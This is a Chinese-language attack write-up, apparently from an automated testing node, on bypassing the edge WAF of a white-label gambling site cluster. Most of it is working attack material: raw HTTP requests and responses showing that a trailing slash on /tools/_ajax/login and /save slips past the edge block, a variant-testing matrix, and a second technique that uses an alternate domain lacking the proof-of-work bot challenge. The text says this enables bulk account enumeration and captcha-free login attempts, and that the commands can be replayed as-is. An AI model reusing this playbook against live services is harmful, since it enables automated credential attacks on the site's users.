# 边缘 WAF 路径规范化差异绕过（site 1432 /tools/_ajax）

> 适用范围：白标博彩站群 H5（Vite SPA + Spring `/tools/_ajax/*` JSON 信封 API），前置 kiwicdn/openresty 边缘。
> 两种可叠加的绕过面：A 路径规范化差异（单尾斜杠）；B 同后端但无 silent_xdp 挑战的备选边缘。

## 0) 前置条件

- 零凭据：不需要账号、JSESSIONID、Authorization。
- 必须直连：`curl -sk --noproxy '*'`（走本机/平台代理会换出口 IP，导致边缘判定与 `__waf_hv` 绑定失效，是最常见的假阴性来源）。
- SNI 可以直接用 IP（`-k` 跳过证书校验），后端按端口/vhost 分流。
- 请求头必填：`Content-Type: application/json`、`User-UUID`、`X-Build-Info`。
- 栈指纹：响应头 `x-site-id: 1432`；`GET /` → ~5912B SPA，引用 `/assets/js/index-<hash>.js`。
- 同后端指纹（取一份留底，后续用来比对备选边缘）：
  `POST /tools/_ajax/getSiteInitData/` body `{}` → 200 / ~312911B，
  `data.backData.config` 含 `siteId`、`sitePath`、`apiPrefix`、`capchaType`。

## 1) 手法 A —— 单尾斜杠绕过边缘路径匹配

**原理**：边缘按**原始 URI 字符串**（前缀或精确）匹配敏感路径并直接 403，不做尾斜杠归一化；
而 Spring MVC 默认 `.../login` 与 `.../login/` 命中同一 handler。两者不一致 → 加一个 `/` 即穿透边缘到达业务层。

### 1.1 基线（被拦）

```http
POST /tools/_ajax/login HTTP/1.1
Host: <IP>:8443
Content-Type: application/json
User-UUID: 11111111-1111-1111-1111-111111111111
X-Build-Info: none

{"loginName":"a","loginPwd":"b"}
```

→ `HTTP/1.1 403`，416 字节边缘 WAF 页：

```html
<!doctype html><meta charset="utf-8"><script>
window.cdn_var_client_ip="<出口IP>";window.cdn_var_node_ip="<边缘IP>";...
</script>.../.well-assets/error-page?status=403&page_key=ref%3A2control channel<...>
```

### 1.2 绕过（放行）

```
POST /tools/_ajax/login/ HTTP/1.1        ← 只加一个尾斜杠，header/body 完全不变
```

→ `HTTP/1.1 200`，98 字节业务响应：

```json
{"code":"fail","data":{},"msg":"账号或者密码错误！","msgPoto":null}
```

### 1.3 写接口复验（证明是通用路径差异，不是单路由特例）

```
POST /tools/_ajax/save/   {"loginName":"<随机名>","loginPwd":"Test123456","realName":"%E6%B5%8B%E8%AF%95","idNumberType":1}
```

→ `HTTP/1.1 200`：

```json
{"code":"error","data":{"isValidate":true,"codePhotoKey":null,"isdefault":false,"capchaType":6},"msg":"验证失败，请重新刷新。"}
```

即请求已进入后端注册校验逻辑（回显 `capchaType:6` 说明走到了验证码判定），而非停在边缘。

### 1.4 必做变体矩阵（用于排除 404 / 缓存 / 归一化的假象）

| 变体 | 结果 |
|---|---|
| `/tools/_ajax/login` | 403（边缘 416B） |
| **`/tools/_ajax/login/`** | **200 / 98B 业务 JSON** ← 唯一命中 |
| `/tools/_ajax//login` | 403 |
| `/tools/_ajax/Login` | 404 |
| `/tools/_ajax/login?x=1` | 403 |
| `/tools/_ajax/%6cogin` | 502 |
| `GET /tools/_ajax/login` | 405 |

结论：只有「单尾斜杠」这一形态成立 → 是边缘与后端路由匹配策略不一致，不是 WAF 规则缺失、也不是缓存差异。
必须配合 `--path-as-is`，否则客户端/库可能自行把 `//`、`%2f` 归一化，绕过失效。

## 2) 手法 B —— 同后端但无 silent_xdp 挑战的备选边缘

**背景**：主入口 `:8443` 由边缘下发静默人机挑战（PoW）：

```
GET / → 200 / 537B
<script>_={"challenge_uri":"/.well-assets/__waf_human_challenge","mode":"silent_xdp",...}</script>
```

要拿到真正的 SPA / 调 API，必须先解 PoW 换 `__waf_hv`（且绑定出口 IP），批量自动化成本高。
站群中另一条 CNAME 到同一 kiwicdn 边缘集群的白标域名，**后端是同一个 site，但没有部署这套挑战**。

### 2.1 同后端三件套（缺一不可）

| 检查 | 期望 | 意义 |
|---|---|---|
| `GET /` | 200 / 5912B，sha256 与主入口 SPA 逐字节相同（本例 `1130f5f6fd0be2dc...`） | 同一前端构建 |
| `POST /tools/_ajax/getSiteInitData/ {}` | 200 / ~312911B，`siteId`/`sitePath`/`apiPrefix`/`capchaType` 与主入口逐字段一致 | 同一站点配置面 |
| `POST /tools/_ajax/getServerTimeMillisecond/ {}` | 200 / 111B `{"code":"success","data":{"serverTime":<ms>},"msg":null,"msgPoto":null}`，**全程无 `__waf_hv`、无挑战页** | 可达且免挑战 |

同时对照：`Server: kiwicdn`、`Set-Cookie: JSESSIONID=...`（业务侧会话，非边缘挑战票）。

### 2.2 阴性对照（必做）

```
POST /tools/_ajax/zz8k4m2q9x/  {}   → 404 / 574B openresty 原生 404
```

与业务档 111B 完全分离 → 排除"该域任意路径都回 200"的伪绕过。

### 2.3 边界（不要夸大，也不要越界）

- 该备选域只对 `/tools/` 二级段放行；`POST /api/gohal/bffApi`、`/api/backstage/upload`、`/api/pay/notify/*`
  各回 `405 / 556B openresty「405 Not Allowed」`；`GET /api/` 回同一 sha 的 5912B SPA。
  **即该域不提供绕开 `/tools/` 白名单的 `/api/` 入口，不要据此主张资金链路或后台可达。**
- 本手法只主张：同一后端获得一条**无需解 PoW 的自动化信道**，可用于批量调用该后端已有的匿名接口
  （本案配套的是 `/tools/_ajax/checkPhone` 账号枚举 oracle 与 `/tools/_ajax/login` 无验证码登录 oracle）。

## 3) 判读速查 / 常见失败原因

| 现象 | 含义 / 处置 |
|---|---|
| 403 + 416B + 含 `cdn_var_client_ip` / `error-page?status=403` | 被边缘拦。检查是否漏了单尾斜杠；确认 `--path-as-is` 生效 |
| 404 + 574B openresty 原生页 | 路径不存在。既非绕过成功也非被拦，换 action |
| 405 | 方法不对（GET 打 POST 路由） |
| 200 + 5912B + `index-<hash>.js` | 落到 SPA fallback，后端没收到该 action（前缀/路由拼错） |
| 200 + 96~120B + `{"code","data","msg","msgPoto"}` 四键 | 业务档，绕过成立 |
| 反复出现 silent_xdp 挑战页 | 还在带挑战的入口，需先解 PoW 或换边缘 |
| 走了代理后结果全变 | 出口 IP 变化：`__waf_hv` 绑 IP、边缘按 IP 限速。统一 `--noproxy '*'` |
| 同一 action 换站就不灵 | 该站点可能已上线尾斜杠归一化（边缘改成 301/规范化后再判定），需重跑 1.4 矩阵 |

## 4) 影响与未验证边界

- 影响：8443 上已有的账号枚举 / 登录 oracle 从"每请求都要解 PoW"变成"可全自动批量"；
  注册等写接口也可直达业务校验层。
- **未验证**：其它被拦 action（如 185/192/199 等）是否同样被单尾斜杠放行，本轮未逐一测；
  只对 `login`、`save` 两例有实测证据。复用时按 1.4 矩阵逐条确认，不要一刀切推断。
- 不主张：后台管理入口、SQL 执行、提现/充值回调等资金链路可达性。

## 5) 复现 provenance

- 2026-11-08 19:40–19:55 UTC，本机 Linux（ARTEX 执行节点），curl 8.18.0，`--noproxy '*'`，SNI=IP。
- 手法 A 工件：`/root/artex/data/tasks/153/i52280/`（7 变体逐发落盘）。
- 手法 B 工件：`resp_root.html`、`hdr_root.txt`、`t1.sh`、`t2.sh`、`t3.sh`（同目录）。
- 全部为本机直连，未在平台流量代理中留快照，故未绑定 traffic ID；以上命令可原样复放。